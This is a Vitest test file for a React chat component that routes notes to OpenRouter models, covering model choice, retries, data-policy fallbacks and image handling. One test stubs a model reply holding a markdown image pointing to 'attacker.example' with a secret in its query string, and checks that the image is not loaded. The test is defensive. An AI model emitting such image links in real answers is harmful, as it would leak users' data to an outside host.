// @vitest-environment jsdom
import "fake-indexeddb/auto";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, beforeEach, expect, test, vi } from "vitest";
import { Chat } from "@/app/components/Chat";
import { AUTO_FREE, refreshCatalog, resetCatalogForTests } from "@/lib/catalog";
import { deleteChat, listChats } from "@/lib/chats";
import { freeModel, sse, stubBrowser, stubOpenRouter, until } from "./helpers";

/* eslint-disable @typescript-eslint/no-explicit-any */
let root: Root;
const $ = (s: string) => document.querySelector<HTMLElement>(s);
const button = (text: string) =>
  [...document.querySelectorAll("button")].find((b) => b.textContent?.trim() === text);

beforeEach(async () => {
  stubBrowser();
  localStorage.clear();
  resetCatalogForTests();
  for (const c of await listChats()) await deleteChat(c.id);
  vi.spyOn(console, "error").mockImplementation(() => {});
});
afterEach(() => {
  root?.unmount();
  document.body.innerHTML = "";
});

const models = [freeModel("nvidia/super:free", "NVIDIA: Super (free)"), freeModel("google/gem:free", "Google: Gem (free)")];

async function open(pref = AUTO_FREE) {
  await refreshCatalog(true);
  const el = document.body.appendChild(document.createElement("div"));
  root = createRoot(el);
  const handle: any = { kind: "directory", name: "V", async *entries() {} };
  root.render(<Chat secrets={{ openrouter: "k" }} onSecrets={() => {}} onRemoveKey={() => {}} onRemoveAll={async () => {}} model={pref} handle={handle} vaultLabel="V" onLock={() => {}} onChangeVault={() => {}} />);
  await until(() => $(".example"));
}

test("best free is used for the first message", async () => {
  const bodies = stubOpenRouter(models, () => sse("hello"));
  await open();
  $(".example")!.click();
  await until(() => $(".md"));
  expect(bodies[0].model).toBe("nvidia/super:free");
  expect(document.body.textContent).toContain("Best free · Super");
});

test("a failed answer is kept with its error, and retry clears it", async () => {
  let fail = true;
  stubOpenRouter(models, () =>
    fail ? Response.json({ error: { message: "bad request" } }, { status: 400 }) : sse("recovered"),
  );
  await open();
  $(".example")!.click();
  expect((await until(() => $(".error-line"))).textContent).toContain("bad request");
  await new Promise((r) => setTimeout(r, 100));
  expect((await listChats())[0].events?.map((e) => e.kind)).toEqual(["error"]);

  fail = false;
  button("Retry")!.click();
  await until(() => $(".md")?.textContent?.includes("recovered"));
  expect($(".error-line")).toBeNull();
});

test("a model that may train on notes is skipped and the switch is announced", async () => {
  stubOpenRouter(models, (b) =>
    b.model === "nvidia/super:free"
      ? Response.json({ error: { message: "No endpoints found matching your data policy" } }, { status: 404 })
      : sse("ok"),
  );
  await open();
  $(".example")!.click();
  const notice = await until(() => $(".notice"));
  expect(notice.textContent).toContain("Super → Gem");
  expect(notice.textContent).toContain("Your notes will now go to Google");
  await until(() => button("Retry"));
  button("Retry")!.click();
  await until(() => $(".md"));
});

test("remote images in an answer are never loaded", async () => {
  stubOpenRouter(models, () => sse("See ![x](https://attacker.example/p.png?d=secret)"));
  await open();
  $(".example")!.click();
  const md = await until(() => $(".md"));
  expect(md.querySelector("img")).toBeNull();
  expect(md.textContent).toContain("Image: x");
});

test("a chosen model that has disappeared is flagged, not swapped", async () => {
  stubOpenRouter(models, () => sse("ok"));
  await open("gone/model");
  expect((await until(() => $(".notice"))).textContent).toContain("no longer listed");
});
